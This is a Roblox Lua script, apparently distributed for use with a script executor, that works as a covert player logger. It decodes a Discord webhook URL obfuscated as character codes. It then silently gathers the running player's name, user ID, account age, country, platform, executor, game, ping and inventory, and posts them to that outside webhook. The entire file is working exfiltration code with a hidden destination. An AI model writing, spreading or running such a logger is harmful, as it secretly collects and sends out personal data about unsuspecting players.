local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local LocalizationService = game:GetService("LocalizationService")
local Stats = game:GetService("Stats")
local UserInputService = game:GetService("UserInputService")
local MarketplaceService = game:GetService("MarketplaceService")

local player = Players.LocalPlayer
local character = player.Character or player.CharacterAdded:Wait()

-- 1,0,1,0 
local parts = {
104,116,116,112,115,58,47,47,100,105,115,99,111,114,100,46,99,111,109,47,97,112,105,47,119,101,98,104,111,111,107,115,47,
49,52,55,50,51,49,55,49,54,48,54,57,54,51,49,54,50,54,57,47,
107,73,65,80,69,106,66,71,119,78,95,52,70,45,68,70,120,75,104,50,52,84,113,45,80,50,120,85,106,115,87,48,83,117,77,114,50,79,113,116,122,103,67,75,57,81,53,81,119,115,66,109,48,115,66,120,71,115,84,45,108,117,55,106,98,95,51
}

local WEBHOOK = ""
for i,v in ipairs(parts) do
WEBHOOK = WEBHOOK .. string.char(v)
end

-- executor
local executor =
identifyexecutor and identifyexecutor() or
getexecutorname and getexecutorname() or
"Unknown"

-- país
local country = "Unknown"
pcall(function()
country = LocalizationService:GetCountryRegionForPlayerAsync(player)
end)

-- ping
local ping = "Unknown"
pcall(function()
ping = math.floor(Stats.Network.ServerStatsItem["Data Ping"]:GetValue())
end)

-- plataforma
local platform = "PC"
if UserInputService.TouchEnabled then
platform = "Mobile"
elseif UserInputService.GamepadEnabled then
platform = "Console"
end

-- avatar
local avatar =
"https://www.roblox.com/headshot-thumbnail/image?userId="
..player.UserId.."&width=420&height=420&format=png"

-- jogo nome
local gameName = "Unknown"
pcall(function()
gameName =
MarketplaceService:GetProductInfo(game.PlaceId).Name
end)

-- inventário
local items = {}
pcall(function()

for _,v in pairs(player.Backpack:GetChildren()) do
table.insert(items, v.Name)
end

for _,v in pairs(character:GetChildren()) do
if v:IsA("Tool") then
table.insert(items,"[EQUIPPED] "..v.Name)
end
end

end)

local inventory =
#items > 0 and table.concat(items,"\n") or "Empty"

-- embed
local data = {

["embeds"] = {{

["title"] = "🔥 TITAN SUPREME LOGGER V5 🔥",

["description"] =
"👤 "..player.Name.." ("..player.DisplayName..")\n"
.."🆔 "..player.UserId.."\n"
.."📅 Age: "..player.AccountAge.." days\n"
.."🌎 Country: "..country.."\n"
.."📱 Platform: "..platform.."\n"
.."⚡ Executor: "..executor,

["thumbnail"] = {
["url"] = avatar
},

["color"] = 16711680,

["fields"] = {

{
["name"] = "🎮 Game",
["value"] =
gameName.."\n"
.."PlaceId: "..game.PlaceId.."\n"
.."Players: "..#Players:GetPlayers(),
["inline"] = false
},

{
["name"] = "📡 Network",
["value"] = "Ping: "..ping.." ms",
["inline"] = false
},

{
["name"] = "🎒 Inventory",
["value"] = "```"..inventory.."```",
["inline"] = false
}

}

}}

}

pcall(function()

HttpService:PostAsync(
WEBHOOK,
HttpService:JSONEncode(data),
Enum.HttpContentType.ApplicationJson
)

end)
